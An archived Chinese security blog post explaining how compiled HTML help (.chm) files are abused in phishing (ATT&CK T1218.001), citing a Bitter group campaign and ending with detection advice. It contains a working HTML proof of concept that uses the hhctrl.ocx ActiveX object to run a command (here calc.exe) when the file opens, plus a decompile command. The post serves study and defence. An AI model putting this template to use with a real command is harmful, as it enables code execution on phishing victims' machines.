---
title: 邮件钓鱼与T1218.001
author: Rvn0xsy
blog_name: 倾旋的博客
blog_url: https://payloads.online/
source_url: https://payloads.online/archivers/2023-09-18/phishing
published_at: '2023-09-18'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Phishing
summary: 📌 攻击者可能会滥用编译的 HTML 文件 （.chm） 来隐藏恶意代码。CHM文件通常作为Microsoft HTML帮助系统的一部分分发。CHM文件是各种内容的压缩编译，如HTML文档，图像和脚本/Web相关的编程语言，如VBA，JScript，Java和ActiveX。CHM
  内容使用由 HTML 帮助可执行程序...
license: 版权归原作者所有
content_hash: sha256:b58f3989efbeee6382e1079ee759b07e87b816576a68b662264e59bfedca169c
---

> **原文标题**：邮件钓鱼与T1218.001
> **作者 / 博客**：Rvn0xsy（[倾旋的博客](https://payloads.online/)）
> **原文链接**：<https://payloads.online/archivers/2023-09-18/phishing>
> **发布日期**：2023-09-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2023.09.18·
倾旋

本文目录

- - [背景](#背景)
  - [CHM文件打开的过程](#chm文件打开的过程)
  - [CHM的Payload](#chm的payload)
    - [如何构建CHM文件？](#如何构建chm文件)
  - [CHM文件执行命令的防御措施](#chm文件执行命令的防御措施)
  - [参考](#参考)

📌 攻击者可能会滥用编译的 HTML 文件 （.chm） 来隐藏恶意代码。CHM文件通常作为Microsoft HTML帮助系统的一部分分发。CHM文件是各种内容的压缩编译，如HTML文档，图像和脚本/Web相关的编程语言，如VBA，JScript，Java和ActiveX。CHM 内容使用由 HTML 帮助可执行程序 （hh.exe） 加载的 Internet Explorer 浏览器的基础组件显示。 - 摘自 ATT&CK [System Binary Proxy Execution: Compiled HTML File, Sub-technique T1218.001 - Enterprise | MITRE ATT&CK®](https://attack.mitre.org/techniques/T1218/001/)

## 背景

[![0](./images/01.webp)](https://images.payloads.online/2024-07-29-9c23ae3e32974727854fe650b5d94e641f5d33fa6fff2ff2aca32a224127b8e4.png)

今天中午看到一份关于[Bitter组织针对亚太地区能源部门发起钓鱼活动](https://intezer.com/blog/research/phishing-campaign-targets-nuclear-energy-industry/)分析报告，其中@Ryan Robinson 2023年3月24日对该组织使用的CHM样本进行了分析。于是开始详细了解为什么CHM格式在钓鱼中可以发挥如此大的价值。

## CHM文件打开的过程

CHM文件是各种内容的压缩编译，如HTML文档，图像和脚本/Web相关的编程语言，在CHM打开时，会调用IE浏览器的基础组件解析显示,双击打开CHM文件其实本质上是创建了一个hh.exe的进程。

[![1](./images/02.webp)](https://images.payloads.online/2024-07-29-eab40d97f6ec3c24b6f998a624539ba37ed83871a7c7c07c00dddb5dad7d9ce9.png)

## CHM的Payload

CHM文件可以通过hh.exe进行反编译：

```bash
hh.exe -decompile %temp%  payload.chm
```

### 如何构建CHM文件？

可以使用`Microsoft HTML Help Workshop`工具创建CHM文件，FILES指的是目录，OPTIONS指的是文档基本信息：

[![2](./images/03.webp)](https://images.payloads.online/2024-07-29-46f7eb69f2f9cfa3972058713818f15955e891fb99252bae45c6209f88a87e69.png)

```html
<html>
    <head>
<OBJECT id="Test" type="application/x-oleobject" classid="clsid:52a2aaae-085d-4187-97ea-8c30db990436" codebase="hhctrl.ocx#Version=5,02,3790,1194" width="1" height="1">
<PARAM name="Command" value="ShortCut">
<PARAM name="Button" value="Bitmap:shortcut">
<PARAM name="Item1" value=",cmd.exe, /c calc.exe">
<PARAM name="Item2" value="273,1,1">
</object>
<script>
Test.HHClick();
</script>
</head>
<body>
<h1>Hello</h1>
</body>
</html>
```

在这段代码中，调用了`hhctrl.ocx`COM组件，该组件的方法可以执行命令：

[![3](./images/04.webp)](https://images.payloads.online/2024-07-29-037a6f715f47a2e3cde7a7ab2ce97301f632f4858252dfaf9196e8a54ba4da84.png)

COM组件方法列表：[CLSID 52A2AAAE-085D-4187-97EA-8C30DB990436 | HHCtrl Object | STRONTIC](https://strontic.github.io/xcyclopedia/library/clsid_52A2AAAE-085D-4187-97EA-8C30DB990436.html)

[![4](./images/05.webp)](https://images.payloads.online/2024-07-29-c1ef1cd6eac332ebc0ad3f7fdb6c7a8827454261cc4f41152542bda3581dd8d2.png)

Atomic [atomic-red-team/atomics/T1218.001/src/T1218.001.html at master · redcanaryco/atomic-red-team (github.com)](https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1218.001/src/T1218.001.html) 给出的测试用例代码调用的是Click方法，我测试了HHClick也能够触发。

我在本地尝试编译了一个弹出计算器的CHM文档，上传至VirusTotal进行分析：

[![5](./images/06.webp)](https://images.payloads.online/2024-07-29-af545bb4f3c853f8a569cf68ab877948a6cf8feb189f79701163af63aaa54b57.png)

在ATT&CK中也提到有攻击组织采用调用ActiveX对象的方法来对文件进行操作，这个过程可能不会创建进程：

[![6](./images/07.webp)](https://images.payloads.online/2024-07-29-8beb342548a5e4d3c052715bd5b4e0fb7e7a602d5988fb65547c432a0eeb420d.png)

## CHM文件执行命令的防御措施

这里可以直接总结一下ATT&CK矩阵上的建议：

1. 阻止CHM文件的下载
2. 进程监控，监视和分析hh.exe的执行和参数。将最近调用的hh.exe与已知良好参数的先前历史记录进行比较，以确定异常和潜在的对抗性活动（例如：混淆和/或恶意命令）。非标准进程执行树也可能指示可疑或恶意行为，例如，如果hh.exe是与其他对抗性技术相关的可疑进程和活动的父进程。

## 参考

- [CLSID 52A2AAAE-085D-4187-97EA-8C30DB990436 | HHCtrl Object | STRONTIC](https://strontic.github.io/xcyclopedia/library/clsid_52A2AAAE-085D-4187-97EA-8C30DB990436.html)
- [Phishing Campaign Targets Chinese Nuclear Energy Industry (intezer.com)](https://intezer.com/blog/research/phishing-campaign-targets-nuclear-energy-industry/)
- [T1218.001 - Explore Atomic Red Team](https://atomicredteam.io/defense-evasion/T1218.001/)
- [atomic-red-team/atomics/T1218.001/src/T1218.001.html at master · redcanaryco/atomic-red-team (github.com)](https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1218.001/src/T1218.001.html)
- [System Binary Proxy Execution: Compiled HTML File, Sub-technique T1218.001 - Enterprise | MITRE ATT&CK®](https://attack.mitre.org/techniques/T1218/001/)
- [Microsoft HTML Help Workshop](https://www.helpndoc.com/downloads/htmlhelp.exe)

[phishing](https://payloads.online/tags/phishing)[←某安全数据交换系统的漏洞挖掘](https://payloads.online/archivers/2023-09-18/code-auditing/)[VsCode扩展中的DLL注入器→](https://payloads.online/archivers/2023-09-08/vscode-dll/)
